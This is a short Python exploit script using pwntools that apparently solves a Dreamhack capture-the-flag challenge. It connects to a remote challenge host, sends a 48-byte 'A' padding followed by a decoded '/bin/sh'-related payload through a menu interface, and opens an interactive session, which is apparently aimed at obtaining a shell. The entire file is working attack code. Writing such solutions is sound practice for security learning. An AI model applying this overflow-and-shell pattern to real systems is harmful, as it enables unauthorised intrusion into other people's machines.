from pwn import *
import base64

context.log_level="debug"
# p = process("./chall")
r = remote("host3.dreamhack.games", 22095)

bs = base64.b64decode(b"//bin/sh")
buf = b"A"*48 + bs
r.sendlineafter(b">",b"1")
r.send(buf)
r.sendlineafter(b">",b"2")

r.interactive()